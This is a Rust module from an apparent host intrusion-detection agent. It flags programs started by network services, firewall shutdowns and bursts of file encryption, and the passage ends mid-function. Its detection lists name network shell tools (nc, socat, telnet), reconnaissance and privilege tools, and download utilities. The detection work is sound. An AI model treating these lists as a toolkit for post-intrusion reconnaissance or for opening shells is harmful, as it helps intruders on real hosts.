//! Rules about programs as they start, by what they are asked to do.

use super::code::{self, Given};
#[cfg(unix)]
use super::places::{self, Places};
use super::secrets::names;
use super::sends::{self, PACKERS, PASSERS, SENDERS};
use super::{today, without_numbers, Memory};
use crate::config::Config;
use crate::detect::procs::{self, norm_name, program_name, Captured};
use crate::util::{basename, clip};
use std::cell::RefCell;
use std::collections::{BTreeMap, HashMap, HashSet, VecDeque};
use std::path::Path;
use std::time::{Duration, Instant};
use tripvex_common::{Finding, ProcInfo, Severity};

pub const SERVICE_RULE: &str = "proc.service_program";
pub const UPLOAD_RULE: &str = "proc.upload";
pub const FIREWALL_RULE: &str = "net.firewall_off";

// ------------------------------------------------------------------- names

/// Is this one file that is many programs, told by how it is called?
pub fn many_programs(file: &str) -> bool {
    matches!(
        file,
        "busybox" | "busybox.static" | "bbsuid" | "toybox" | "coreutils" | "uutils"
    ) || file.contains("tables-") && file.contains("multi")
}

fn applet(word: &str) -> String {
    // (`busybox --list` is no program in it. A login shell is called "-sh".)
    if word.starts_with("--") && !word.starts_with("--coreutils-prog") {
        return String::new();
    }
    let w = basename(word);
    norm_name(
        w.strip_prefix('-')
            .filter(|_| !w.starts_with("--"))
            .unwrap_or(w),
    )
}

/// What a program is called, whichever name its file has: one file can be many
/// programs (busybox, `xtables-nft-multi`), told by how it was called.
pub fn name_of(p: &ProcInfo) -> String {
    let file = norm_name(program_name(&p.exe));
    if file.is_empty() {
        return norm_name(&p.name);
    }
    if !many_programs(&file) {
        return without_gnu(file);
    }
    let mut words = p.cmdline.split_whitespace();
    let mut first = applet(words.next().unwrap_or(""));
    if first == file || many_programs(&first) {
        first = applet(words.next().unwrap_or(""));
    }
    match first.is_empty() {
        true => norm_name(&p.name),
        false => first,
    }
}

/// On Ubuntu 26.04 `cp` is a link to `gnucp`, and so are `mv`, `rm` and
/// others; the package has all of the coreutils by such names.
fn without_gnu(n: String) -> String {
    const COREUTILS: &[&str] = &[
        "b2sum",
        "base32",
        "base64",
        "basenc",
        "cat",
        "chcon",
        "chgrp",
        "chmod",
        "chown",
        "chroot",
        "cksum",
        "comm",
        "cp",
        "csplit",
        "cut",
        "date",
        "dd",
        "df",
        "dir",
        "du",
        "echo",
        "env",
        "expand",
        "fmt",
        "fold",
        "groups",
        "head",
        "hostid",
        "id",
        "install",
        "join",
        "kill",
        "link",
        "ln",
        "logname",
        "ls",
        "md5sum",
        "mkdir",
        "mkfifo",
        "mknod",
        "mktemp",
        "mv",
        "nice",
        "nl",
        "nohup",
        "nproc",
        "numfmt",
        "od",
        "paste",
        "pinky",
        "pr",
        "printenv",
        "printf",
        "pwd",
        "readlink",
        "realpath",
        "rm",
        "rmdir",
        "runcon",
        "seq",
        "sha1sum",
        "sha224sum",
        "sha256sum",
        "sha384sum",
        "sha512sum",
        "shred",
        "shuf",
        "sleep",
        "sort",
        "split",
        "stat",
        "stdbuf",
        "stty",
        "sum",
        "sync",
        "tac",
        "tail",
        "tee",
        "test",
        "timeout",
        "touch",
        "tr",
        "truncate",
        "tsort",
        "tty",
        "uname",
        "unexpand",
        "uniq",
        "unlink",
        "uptime",
        "users",
        "vdir",
        "wc",
        "who",
        "whoami",
        "yes",
    ];
    let plain = n.strip_prefix("gnu").filter(|p| COREUTILS.contains(p));
    plain.map(str::to_string).unwrap_or(n)
}

/// The name without what a distribution adds to it.
fn plain_name(n: String) -> String {
    let n = without_gnu(n);
    // `coreutils --coreutils-prog-shebang=cat /usr/bin/cat x`
    if let Some((_, prog)) = n
        .strip_prefix("--coreutils-prog")
        .and_then(|o| o.split_once('='))
    {
        return prog.to_string();
    }
    match n.as_str() {
        "socat1" | "socat2" => "socat",
        "wget2" => "wget",
        "inetutils-telnet" | "telnet.netkit" | "telnet-ssl" => "telnet",
        "sudo.ws" | "sudo-rs" => "sudo",
        "su-rs" => "su",
        "w.procps" => "w",
        "7zzs" => "7zz",
        "gpg1" => "gpg",
        _ => return n,
    }
    .into()
}

/// The same, going by the file alone.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn file_called(path: &str) -> String {
    plain_name(norm_name(basename(path)))
}

/// What a program is called in the lists here. A file can have a name that
/// says little, and the program another (`insmod` is `kmod`): then that one.
/// Whoever starts a program can choose it, so it is never an excuse.
pub fn called(p: &ProcInfo) -> String {
    let file = plain_name(name_of(p));
    let listed = |n: &str| {
        [LOOKING_AROUND, SENDERS, PACKERS]
            .iter()
            .any(|l| l.contains(&n))
    };
    if !listed(&file) {
        let argv0 = basename(p.cmdline.split_whitespace().next().unwrap_or(""));
        let argv0 = plain_name(norm_name(argv0));
        if listed(&argv0) {
            return argv0;
        }
    }
    file
}

/// The arguments, without the program's name (and without that of a script's
/// interpreter: `/usr/bin/python3 /usr/sbin/ufw disable`).
pub fn arguments(p: &ProcInfo) -> Vec<&str> {
    let words: Vec<&str> = p.cmdline.split_whitespace().collect();
    let name = name_of(p);
    let at = |n: &str| {
        words
            .iter()
            .take(3)
            .position(|w| norm_name(basename(w)) == n)
    };
    let mut skip = at(&name).or_else(|| at(&norm_name(&p.name))).unwrap_or(0) + 1;
    if name.starts_with("--coreutils-prog-shebang=") {
        skip += 1;
    }
    words.get(skip..).unwrap_or_default().to_vec()
}

/// The dynamic loader: every program needs it, and it can start one itself.
pub fn is_loader(path: &str) -> bool {
    let name = basename(path);
    (name.starts_with("ld-") || name.starts_with("ld.so")) && name.contains(".so")
}

/// `/lib64/ld-linux-x86-64.so.2 /usr/bin/id`: the program that really runs.
pub(super) fn behind_loader(p: &ProcInfo) -> Option<ProcInfo> {
    if !is_loader(program_name(&p.exe)) {
        return None;
    }
    let words: Vec<&str> = p.cmdline.split_whitespace().collect();
    let words = &words[loaded(&words)?..];
    Some(ProcInfo {
        name: basename(words[0]).chars().take(15).collect(),
        exe: words[0].to_string(),
        cmdline: words.join(" "),
        shell: None,
        ..p.clone()
    })
}

/// Where in the loader's command line its program is.
pub(super) fn loaded(words: &[impl AsRef<str>]) -> Option<usize> {
    let mut at = 1;
    while let Some(o) = words.get(at).filter(|w| w.as_ref().starts_with("--")) {
        let value = matches!(
            o.as_ref(),
            "--library-path"
                | "--preload"
                | "--audit"
                | "--argv0"
                | "--inhibit-rpath"
                | "--glibc-hwcaps-prepend"
                | "--glibc-hwcaps-mask"
        );
        at += 1 + usize::from(value);
    }
    (at < words.len()).then_some(at)
}

/// Those that start what they are given and wait for it.
const LAUNCHERS: &[&str] = &[
    "timeout", "gtimeout", "xargs", "nice", "ionice", "stdbuf", "time", "flock", "unshare",
    "script", "setarch", "linux32", "linux64", "taskset", "chrt", "watch", "sudo", "doas",
    "runuser", "setpriv", "env", "nohup", "setsid", "prlimit", "numactl", "parallel", "chronic",
    "ltrace", "strace",
];

pub fn launches(p: &ProcInfo) -> bool {
    let of = |p: &ProcInfo| LAUNCHERS.contains(&called(p).as_str());
    of(p) || behind_loader(p).is_some_and(|p| of(&p))
}

/// The program that one of them was told to start, if only options and numbers
/// stand before it: `timeout -k 3 5 id`.
fn launched<'a>(name: &str, args: &[&'a str]) -> Option<&'a str> {
    let filler = |a: &&&str| {
        a.starts_with('-') || a.contains('=') || a.starts_with(|c: char| c.is_ascii_digit())
    };
    let mut words = args.iter().take(12).filter(|a| !filler(a));
    if name == "flock" {
        words.next(); // the lock
    }
    words.next().copied()
}

/// How many launchers are looked past.
pub const LAUNCHERS_DEEP: usize = 2;

// ---------------------------------------------------------------- captured

/// Programs whose arguments decide, and that are gone before the next pass.
const BRIEF: &[&str] = &[
    "curl",
    "wget",
    "nc",
    "ncat",
    "netcat",
    "nc.openbsd",
    "nc.traditional",
    "socat",
    "openssl",
    "gpg",
    "gpg2",
    "age",
    "rage",
    "ccrypt",
    "7z",
    "7za",
    "7zz",
    "7zr",
    "zip",
    "iptables",
    "ip6tables",
    "nft",
    "ufw",
    "systemctl",
    "service",
    "chkconfig",
    "firewall-cmd",
    "rc-service",
    "telnet",
    "setenforce",
    "auditctl",
    "aa-teardown",
];
/// The same, but only where root starts them: an ordinary user could keep the
/// thread that waits busy with these, and does no harm with them.
const BRIEF_OF_ROOT: &[&str] = &[
    "zfs",
    "zpool",
    "btrfs",
    "lvm",
    "lvremove",
    "vgremove",
    "snapper",
    "timeshift",
    "restic",
    "borg",
    "proxmox-backup-client",
    "proxmox-backup-manager",
    "qm",
    "pct",
];

/// Is root starting one of those?
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn worth_a_wait_for_root(program: &str, user: &str) -> bool {
    BRIEF_OF_ROOT.contains(&basename(program)) && user == "root"
}

/// Is it worth a moment's wait to read the arguments of what is starting?
/// Asked in the thread that has to keep up with the kernel. `parent`: who
/// started it, with those that only launch left out.
pub fn worth_a_wait(
    program: &str,
    parent: impl FnOnce() -> Option<ProcInfo>,
    cfg: &Config,
) -> bool {
    let file = norm_name(basename(program));
    let name = plain_name(file.clone());
    let of = |list: &[&str]| list.contains(&name.as_str());
    // (`cat` is started far too often to wait for.)
    let often = matches!(name.as_str(), "cat" | "tee" | "head" | "tail");
    of(BRIEF)
        || !often && (of(PACKERS) || of(PASSERS) || of(SENDERS))
        || many_programs(&file)
        || is_loader(program)
        || parent().is_some_and(|a| procs::is_service(&a, cfg).is_some())
}

// ------------------------------------------------------------------ judged

#[derive(Default)]
pub struct Starts {
    ends: sends::Ends,
    /// (process, start time) that ran a shell: what it runs next is its.
    shells: VecDeque<(u32, u64)>,
    /// Encryption programs that started, by parent, with their user.
    ciphers: BTreeMap<String, (String, VecDeque<Instant>)>,
    /// Shells at a prompt that were reported for it.
    prompts: VecDeque<(u32, u64)>,
}

/// Which of the rules are on.
#[derive(Clone, Copy, Debug)]
pub struct On {
    pub service: bool,
    pub upload: bool,
    pub firewall: bool,
    pub encryption: bool,
}

impl Starts {
    /// Judge what has started. `learn`: these ran before the agent did.
    pub fn judge(
        &mut self,
        cfg: &Config,
        on: On,
        started: &[Captured],
        memory: &mut Memory,
        learn: bool,
    ) -> Vec<Finding> {
        // Many starts of one program: asked once.
        let known = RefCell::new(HashMap::new());
        let whose = |service: &ProcInfo, file: &str| {
            *known
                .borrow_mut()
                .entry((service.pid, file.to_string()))
                .or_insert_with(|| whose_is(service, file))
        };
        self.judge_with(cfg, on, started, memory, learn, &whose)
    }

    fn judge_with(
        &mut self,
        cfg: &Config,
        on: On,
        started: &[Captured],
        memory: &mut Memory,
        learn: bool,
        whose: &dyn Fn(&ProcInfo, &str) -> Whose,
    ) -> Vec<Finding> {
        let mut out = Vec::new();
        let now = Instant::now();
        // The kernel opens a script, and then what is to run it: both are
        // reported.
        let mut scripts: HashSet<(u32, u64)> = HashSet::new();
        let mut opened: HashMap<(u32, u64), &str> = HashMap::new();
        // Who has started another program, or has become one.
        let mut went_on: HashMap<u32, usize> = HashMap::new();
        for (i, c) in started.iter().enumerate() {
            went_on.insert(c.p.pid, i);
            if let Some(a) = c.ancestors.first().filter(|a| a.pid != c.p.pid) {
                went_on.insert(a.pid, usize::MAX);
            }
        }
        for (i, c) in started.iter().enumerate() {
            let above: Vec<&ProcInfo> = c.ancestors.iter().collect();
            let real = behind_loader(&c.p);
            let p = real.as_ref().unwrap_or(&c.p);
            let mut child = Child {
                p,
                above: &above,
                loader: real.as_ref().map(|_| c.p.exe.as_str()),
                of_shell: false,
                script_told: false,
                went_on: went_on.get(&c.p.pid).is_some_and(|last| *last > i),
            };
            if procs::is_shell(&norm_name(&p.name))
                || procs::is_shell(&norm_name(program_name(&p.exe)))
                || procs::is_shell(&name_of(p))
            {
                // proc.service_shell has these, but for one that hides
                // behind the loader.
                if real.is_some() && on.service && !procs::allowed(p, cfg) {
                    out.extend(service_program(&child, cfg, whose, memory, learn));
                }
                if self.shells.len() >= 512 {
                    self.shells.pop_front();
                }
                self.shells.push_back((p.pid, p.start));
                continue;
            }
            if procs::allowed(p, cfg) || procs::allowed(&c.p, cfg) {
                continue;
            }
            if on.service {
                let ran = |p: &ProcInfo| self.shells.contains(&(p.pid, p.start));
                child.of_shell = ran(p)
                    || above
                        .iter()
                        .take(LAUNCHERS_DEEP)
                        .take_while(|a| launches(a))
                        .any(|a| ran(a));
                let id = (p.pid, p.start);
                let mut words = p.cmdline.split_whitespace().skip(1).take(3);
                let before = *opened.entry(id).or_insert(c.p.exe.as_str());
                child.script_told = scripts.contains(&id)
                    || before != c.p.exe && words.clone().any(|w| w == before);
                // `/usr/bin/perl -T /srv/x.cgi`, and it is /srv/x.cgi that
                // was opened.
                if words.any(|w| w == p.exe) {
                    scripts.insert(id);
                }
                out.extend(service_program(&child, cfg, whose, memory, learn));
            }
            if learn {
                continue;
            }
            if on.upload {
                out.extend(sends::sent_file(p, memory));
            }
            if on.firewall {
                out.extend(firewall(p, &above));
            }
            if on.encryption && encrypts(p) {
                out.extend(self.many_ciphers(p, &above, memory, now));
            }
        }
        if on.upload {
            // Of some the arguments could be read only later.
            self.ends.take_up(sends::heard(), started);
            out.extend(sends::sent(&mut self.ends, cfg, memory));
            self.ends.forget(now);
        }
        out
    }

    fn many_ciphers(
        &mut self,
        p: &ProcInfo,
        above: &[&ProcInfo],
        memory: &mut Memory,
        now: Instant,
    ) -> Option<Finding> {
        let by = command_above(above);
        let name = name_of(p);
        if self.ciphers.len() > 256 {
            let recent = |t: &Instant| now.duration_since(*t) < Duration::from_secs(60);
            self.ciphers.retain(|_, c| c.1.back().is_some_and(recent));
            // (Nobody gets rid of what others did by starting many.)
            let users = self.ciphers.values().map(|c| (c.0.as_str(), 1));
            let who = super::encryption::most(users).map(str::to_string);
            if let Some(who) = who.filter(|_| self.ciphers.len() > 256) {
                self.ciphers.retain(|_, c| c.0 != who);
            }
        }
        let key = format!("{}|{}", name, by.map_or(p.ppid, |a| a.pid));
        let c = self.ciphers.entry(key).or_default();
        c.0.clone_from(&p.user);
        c.1.retain(|t| now.duration_since(*t) < Duration::from_secs(60));
        c.1.push_back(now);
        let n = c.1.len();
        if n < super::encryption::MANY {
            return None;
        }
        c.1.clear();
        // A job that does this every night is reported once. At a prompt
        // anything can be typed: that is once for each shell.
        let new = match source(p, above).0 {
            Source::Prompt(pid, start) => {
                let id = (pid, start);
                let new = !self.prompts.contains(&id);
                if new {
                    if self.prompts.len() >= 256 {
                        self.prompts.pop_front();
                    }
                    self.prompts.push_back(id);
                }
                new
            }
            Source::Job(job) => memory.encrypters.learn(job),
        };
        if !new {
            return None;
        }
        Some(
            procs::base(super::encryption::RULE, Severity::High, format!("{} started {} times within a minute to encrypt files", name, n), p)
                .key(format!("starts|{}|{}", name, by.map_or(p.ppid, |a| a.pid)))
                .detail("One file after the other is being encrypted. A backup that encrypts its files one by one looks the same: each such command is reported once. Ransomware made from ordinary tools does exactly this. Look at what started it, and at whether the originals are still there.")
                .ev("started_by", by.map(|a| clip(&a.cmdline, 300)).unwrap_or_default()),
        )
    }
}

/// What starts one program after the other.
#[derive(Clone, Debug, PartialEq)]
pub enum Source {
    /// A shell (process, start time) where anything can be typed.
    Prompt(u32, u64),
    /// A command that does the same every time: its user, the program, and
    /// what was told to start it.
    Job(String),
}

/// Who is behind the start of `p`: which kind, and the command itself.
pub fn source<'a>(p: &ProcInfo, above: &[&'a ProcInfo]) -> (Source, Option<&'a ProcInfo>) {
    let by = command_above(above);
    let at_prompt = by.is_none_or(|a| {
        procs::is_shell(&norm_name(&a.name))
            && !a
                .cmdline
                .split_whitespace()
                .skip(1)
                .any(|w| !w.starts_with('-'))
    });
    let source = if at_prompt {
        by.map_or(Source::Prompt(p.ppid, 0), |a| {
            Source::Prompt(a.pid, a.start)
        })
    } else {
        // (It is written down, so without passwords.)
        let command = super::shown(by.map_or("", |a| &a.cmdline));
        let command = super::without_numbers(&command);
        Source::Job(format!("{}|{}|{}", p.user, name_of(p), command))
    };
    (source, by)
}

/// The command that starts one program after the other: a script can start
/// each from a shell of its own.
fn command_above<'a>(above: &[&'a ProcInfo]) -> Option<&'a ProcInfo> {
    // These start whatever they are told to: what they were told is the
    // command.
    const LAUNCHERS: &[&str] = &[
        "cron",
        "crond",
        "anacron",
        "atd",
        "sshd",
        "sshd-session",
        "systemd",
        "init",
    ];
    let one_line = |a: &ProcInfo| {
        procs::is_shell(&norm_name(&a.name)) && a.cmdline.split_whitespace().nth(1) == Some("-c")
    };
    let i = above.iter().position(|a| !one_line(a));
    match i {
        Some(i) if i > 0 && LAUNCHERS.contains(&name_of(above[i]).as_str()) => Some(above[i - 1]),
        Some(i) => Some(above[i]),
        None => above.last().copied(),
    }
}

// --------------------------------------------------- a service's own children

/// What someone new on a machine looks at or starts first.
const LOOKING_AROUND: &[&str] = &[
    "id",
    "whoami",
    "w",
    "who",
    "last",
    "lastlog",
    "groups",
    "sudo",
    "su",
    "doas",
    "pkexec",
    "crontab",
    "at",
    "passwd",
    "chpasswd",
    "chattr",
    "lsattr",
    "useradd",
    "adduser",
    "usermod",
    "nc",
    "ncat",
    "netcat",
    "nc.openbsd",
    "nc.traditional",
    "socat",
    "telnet",
    "nmap",
    "getcap",
    "setcap",
    "ssh",
    "sshpass",
    "ssh-keygen",
    "script",
    "gdb",
    "strace",
    "nsenter",
    "unshare",
    "docker",
    "kubectl",
    "ifconfig",
    "netstat",
    "ss",
    "arp",
    "lsof",
    "dmesg",
    "mount",
    "ip",
    "getent",
    "wall",
    "chroot",
    "insmod",
    "modprobe",
    "xxd",
    "base64",
    "base32",
];
/// What the services themselves come with.
const SERVICES_OWN: &[&str] = &[
    "rotatelogs",
    "cronolog",
    "logger",
    "suexec",
    "suexec2",
    "php-cgi",
    "fcgiwrap",
    "httxt2dbm",
    "sendmail",
    "postdrop",
    "exim4",
    "msmtp",
    "ssmtp",
    "maildrop",
    "git-http-backend",
];
/// These can bring something onto this host, or run what they are given. So
/// what they are told counts, also when the application uses them every day.
const TOOLS: &[&str] = &[
    "curl", "wget", "cp", "mv", "ln", "install", "dd", "tee", "tar", "bsdtar", "unzip", "7z",
    "7za", "7zz", "7zr", "gzip", "gunzip", "base64", "sed", "git", "rsync", "scp",
];
/// An application that fetches from more addresses than this fetches from
/// anywhere: one more says nothing.
const ADDRESSES: usize = 10;

/// Who can change a file, or put another in its place?
#[derive(Clone, Copy, Debug, PartialEq)]
pub enum Whose {
    /// Root alone.
    Roots,
    /// The user the service runs as.
    Services,
    /// It is not there, and the same user can put one there.
    ServicesGone,
    Others,
    /// It is gone, or cannot be asked for without waiting.
    Unknown,
}

#[cfg(unix)]
pub(super) fn whose_is(service: &ProcInfo, file: &str) -> Whose {
    use std::os::unix::fs::MetadataExt;
    let file = Path::new(file);
    // As the service sees it, unless it has ended by now.
    let root = format!("/proc/{}/root/", service.pid);
    let (root, top) = match places::at_once(Path::new(&root)) {
        Some(m) => (root.as_str(), m.uid),
        None => ("/", 0),
    };
    let stat = |p: &Path| places::held_below(root, p).ok()?.metadata().ok();
    let places = Places::of_process(service.pid);
    let real = places.real_below(root, Path::new("/"), file, &mut 1000);
    let Some((real, dir)) = real.as_ref().and_then(|r| Some((r, r.parent()?))) else {
        return Whose::Unknown;
    };
    // (Root in a container of a user's own is another one out here.)
    let is_root = |uid: u32| uid == 0 || top >= 65536 && uid == top;
    let status = crate::util::read_lossy(format!("/proc/{}/status", service.pid));
    let who = status.as_deref().and_then(crate::detect::shells::owner);
    let (uid, groups) = who.unwrap_or((0, Vec::new()));
    let theirs = |m: &std::fs::Metadata| {
        !is_root(uid)
            && !m.file_type().is_symlink()
            && (m.uid() == uid
                || m.mode() & 0o002 != 0
                || m.mode() & 0o020 != 0 && groups.contains(&m.gid()))
    };
    let own = |m: &std::fs::Metadata| {
        is_root(m.uid())
            && !m.file_type().is_symlink()
            && m.mode() & 0o002 == 0
            && (m.mode() & 0o020 == 0 || m.gid() == 0 || !groups.contains(&m.gid()))
    };
    let found = stat(real);
    let near = [&found, &stat(dir)];
    if near.iter().any(|m| m.as_ref().is_some_and(theirs)) {
        return match found {
            Some(_) => Whose::Services,
            None => Whose::ServicesGone,
        };
    }
    if found.is_none() {
        return Whose::Unknown;
    }
    // (Who can change a link on the way is not looked into.)
    match real == file && real.ancestors().all(|p| stat(p).is_some_and(|m| own(&m))) {
        true => Whose::Roots,
        false => Whose::Others,
    }
}

#[cfg(not(unix))]
pub(super) fn whose_is(_service: &ProcInfo, _file: &str) -> Whose {
    Whose::Unknown
}

/// A package's script, which is named after what it belongs to
/// (`nginx.postinst`), or lies where package managers put them. `p`: the
/// process, whose name may be cut.
pub fn package_script(p: &ProcInfo) -> bool {
    const ENDS: &[&str] = &[
        ".postinst",
        ".preinst",
        ".prerm",
        ".postrm",
        // (apk's)
        ".pre-install",
        ".post-install",
        ".pre-upgrade",
        ".post-upgrade",
        ".pre-deinstall",
        ".post-deinstall",
        ".trigger",
    ];
    let named = || {
        let (_, end) = p.name.rsplit_once('.')?;
        let cut = p.name.len() == 15 && !end.is_empty();
        let end = format!(".{}", end);
        ENDS.iter()
            .any(|e| *e == end || cut && e.starts_with(&end))
            .then_some(())
    };
    // apache2-2.4.71-r0.post-upgrade, and that is all that is known of it.
    let version = |n: &str| {
        let mut after = n.split('-').skip(1);
        after.any(|w| w.starts_with(|c: char| c.is_ascii_digit()))
    };
    if p.exe.is_empty() && p.name.len() == 15 && version(&p.name) {
        return true;
    }
    // (Any program can give itself a name, but not another file.)
    in_package_dir(&p.exe) || !procs::network_service(p) && named().is_some()
}

/// Where package managers keep and unpack the scripts of packages. Only root
/// can write there, but for the last: rpm's own names are told by their form.
pub fn in_package_dir(exe: &str) -> bool {
    [
        "/var/lib/dpkg/info/",
        "/var/lib/dpkg/tmp.ci/",
        "/lib/apk/exec/",
        "/usr/lib/apk/exec/",
        "/var/tmp/rpm-tmp.",
    ]
    .iter()
    .any(|d| exe.starts_with(d))
}

fn temp(path: &str) -> bool {
    ["/tmp/", "/var/tmp/", "/dev/shm/"]
        .iter()
        .any(|d| path.starts_with(d) || path == d.trim_end_matches('/'))
}

/// A program that has started, and what is known of how.
#[derive(Clone, Copy)]
struct Child<'a> {
    /// What runs, where the dynamic loader was asked to start it.
    p: &'a ProcInfo,
    above: &'a [&'a ProcInfo],
    loader: Option<&'a str>,
    /// A shell started it, or was there before it.
    of_shell: bool,
    /// It runs a script that was judged as it was opened.
    script_told: bool,
    /// What it started, or became, is judged as well.
    went_on: bool,
}

/// What such a program was told, and what of that is remarkable.
struct Told<'a> {
    name: String,
    args: Vec<&'a str>,
    /// For an interpreter: its program, and the files its options name.
    given: Option<(Given<'a>, Vec<&'a str>)>,
}

impl<'a> Told<'a> {
    fn of(p: &'a ProcInfo) -> Told<'a> {
        let name = called(p);
        // (With "#!" the process has the script's name, and what runs it is
        // in front.)
        let words: Vec<&str> = p.cmdline.split_whitespace().skip(1).collect();
        let read = !p.cmdline.is_empty();
        let given = read.then(|| code::given(&name, &words)).flatten();
        Told {
            args: match given {
                Some(_) => words,
                None => arguments(p),
            },
            name,
            given,
        }
    }
}

/// Started by a network service, without a shell in between.
fn service_program(
    c: &Child,
    cfg: &Config,
    whose: &dyn Fn(&ProcInfo, &str) -> Whose,
    memory: &mut Memory,
    learn: bool,
) -> Option<Finding> {
    let p = c.p;
    if c.of_shell {
        return None;
    }
    let between = c.above.iter().take(LAUNCHERS_DEEP);
    let between = between.take_while(|a| launches(a)).count();
    let service = c.above.get(between).filter(|a| a.pid != p.pid)?;
    let web = procs::is_service(service, cfg)?;
    if procs::is_shell(&norm_name(program_name(&service.exe))) || package_script(service) {
        return None;
    }
    let told = Told::of(p);
    let name = told.name.as_str();
    if name.is_empty() {
        return None;
    }
    let read = !p.cmdline.is_empty();
    // It only starts another program, and that is judged. It can be gone too
    // soon for it to be known who started it.
    let only_starts = LAUNCHERS.contains(&name) && !LOOKING_AROUND.contains(&name);
    let starts = launched(name, &told.args).filter(|_| only_starts);
    let looks = starts.filter(|s| LOOKING_AROUND.contains(&norm_name(basename(s)).as_str()));
    if only_starts && c.went_on || starts.is_some() && looks.is_none() {
        return None;
    }
    let exe = p.exe.trim_end_matches(" (deleted)");
    // Names excuse a program only where nobody but root can put one.
    let roots = || c.loader.is_none() && !temp(exe) && whose(service, exe) == Whose::Roots;
    let excused = || {
        let file = norm_name(program_name(&p.exe));
        let own = !file.is_empty() && file == norm_name(program_name(&service.exe));
        let named = own
            || procs::is_service(p, cfg).is_some()
            || SERVICES_OWN.contains(&name)
            || exe.contains("/cgi-bin/");
        own && p.exe == service.exe || named && roots()
    };
    let mut shows = None;
    let why = match lies_open(service, exe, whose) {
        Some(why) => Some(why),
        None if excused() => return None,
        None if looks.is_some() => looks.map(|s| {
            format!("'{}' was told to start '{}', which tells an intruder where they are, or gets them further", name, clip(s, 100))
        }),
        None => alarming(c, &told, service, whose)
            .or_else(|| {
                let (severity, why) = names_secrets(&told, p, service, whose, memory)?;
                shows = Some(severity);
                Some(why)
            }),
    };
    if why.is_none() && (!web || c.script_told) {
        return None;
    }
    // One of many programs in one file, and not known which.
    let which = many_programs(name);
    // The script counts, not what runs it.
    let what = match &told.given {
        Some((Given::Script(s), _)) => format!("{} {}", name, s),
        Some((Given::Module(m), _)) => format!("{} -m {}", name, m),
        _ if p.exe.is_empty() || many_programs(&norm_name(program_name(&p.exe))) => name.into(),
        _ => p.exe.clone(),
    };
    let what = clip(&what, 300);
    // (It is opened as a program first, and then its interpreter names it: not
    // always in the same pass.)
    let known_as = match &told.given {
        Some((Given::Script(s), _)) if s.starts_with('/') => clip(s, 300),
        _ => what.clone(),
    };
    let by = norm_name(&service.name);
    // (What was alarming with some arguments is not known without them, and
    // neither busybox nor the loader says what was started.)
    let unknown = which || is_loader(program_name(&p.exe));
    let mut new_words = None;
    // (What shows a secret is told of now, and not again for the program.)
    if (why.is_none() || shows.is_some()) && !unknown {
        let book = &mut memory.service_programs;
        let known = !book.learn(format!("{}|{}", by, without_numbers(&known_as)));
        for (key, word) in remarkable(&told, exe, &mut |k| {
            let start = format!("{}|{}|{}", by, name, k);
            book.seen.iter().filter(|s| s.starts_with(&start)).count()
        }) {
            if book.learn(format!("{}|{}|{}", by, name, key)) && new_words.is_none() {
                new_words = Some(word);
            }
        }
        if known && new_words.is_none() && why.is_none() {
            return None;
        }
        new_words = new_words.filter(|_| known);
    }
    if learn {
        return None;
    }
    let (sev, detail) = match (&why, new_words) {
        (Some(why), _) => (shows.unwrap_or(Severity::High), format!("{}. An intruder who can run code inside the service does this without ever starting a shell.", why)),
        (None, Some(word)) => (Severity::Medium, format!("It has started this program before, but not with something like '{}'. If this is not the application's own work (an update, an import), an intruder may be using it to bring files onto this host.", clip(word, 150))),
        (None, None) => (Severity::Medium, "It has not been seen to do that before. Some applications call other programs for their work (to resize pictures, to write a PDF); each of them is reported once. An intruder who can run code inside the service does the same.".to_string()),
    };
    let unread = match read {
        true => "",
        false if which => " Which program of that file it was, and its arguments, could not be read: it had ended by then.",
        false => " Its arguments could not be read: it had ended by then.",
    };
    let through = match (c.loader, c.above.first()) {
        (Some(_), _) => " through the dynamic loader".to_string(),
        (None, Some(a)) if between > 0 => format!(" through '{}'", called(a)),
        _ => String::new(),
    };
    Some(
        procs::base(
            SERVICE_RULE,
            sev,
            format!("{} started {} (pid {})", service.name, what, p.pid),
            p,
        )
        // (Seen again and worse, it is told again.)
        .key(format!(
            "{}|{}|{}|{}",
            by,
            known_as,
            clip(&p.cmdline, 200),
            sev
        ))
        .detail(format!(
            "The service '{}' (pid {}) started '{}' itself{}. {}{}",
            service.name,
            service.pid,
            clip(if read { &p.cmdline } else { &p.exe }, 300),
            through,
            detail,
            unread
        ))
        .ev("service", &service.name)
        .ev("service_pid", service.pid)
        .ev("service_cmdline", clip(&service.cmdline, 300))
        .ev("loader", c.loader.unwrap_or_default()),
    )
}

/// Does this program lie where the service, or whoever uses it, can put
/// files? Then what to say.
fn lies_open(
    service: &ProcInfo,
    exe: &str,
    whose: &dyn Fn(&ProcInfo, &str) -> Whose,
) -> Option<String> {
    if in_uploads(service, exe, whose) {
        return Some(format!(
            "The program lies in a folder for uploads ({})",
            exe
        ));
    }
    let theirs = |w| matches!(w, Whose::Services | Whose::ServicesGone);
    (open_place(exe).0 && theirs(whose(service, exe))).then(|| {
        format!("The program lies among the files the web server hands out, where the service itself can write ({})", exe)
    })
}

/// (`/images/` and the like are only names: elsewhere it counts who can write
/// there.)
fn in_uploads(service: &ProcInfo, file: &str, whose: &dyn Fn(&ProcInfo, &str) -> Whose) -> bool {
    let (served, uploads) = open_place(file);
    uploads
        && (served
            || match whose(service, file) {
                Whose::Services | Whose::ServicesGone => true,
                Whose::Roots => false,
                _ => file.to_ascii_lowercase().contains("upload"),
            })
}

/// (Among the files a web server hands out, in a folder for uploads)
fn open_place(path: &str) -> (bool, bool) {
    // (No file has a longer one.)
    if path.len() > 4096 {
        return (false, false);
    }
    // (`ld.so uploads/x`: from where is not known.)
    let whole = match path.starts_with('/') {
        true => path.to_string(),
        false => format!("/{}", path.trim_start_matches("./")),
    };
    let path = Path::new(&whole);
    (super::web::served(path), super::web::uploads(path))
}

/// What of its arguments can bring something onto this host: for each a key
/// to remember it by, and the word. `known`: how many keys are known that
/// start like this.
fn remarkable<'a>(
    told: &Told<'a>,
    exe: &str,
    known: &mut dyn FnMut(&str) -> usize,
) -> Vec<(String, &'a str)> {
    let tool = TOOLS.contains(&told.name.as_str());
    if !tool && told.given.is_none() {
        return Vec::new();
    }
    let mut out = Vec::new();
    let mut open = false;
    let mut address = None;
    let script_name =
        |p: &str| super::web::script_name(Path::new(p)) || p.ends_with(".sh") || p.ends_with(".so");
    let ran = match told.given {
        Some((Given::Script(s), _)) => s,
        _ => exe,
    };
    for a in told.args.iter().filter(|a| **a != ran).take(200) {
        if a.contains("://") {
            address = address.or(Some(*a));
            continue;
        }
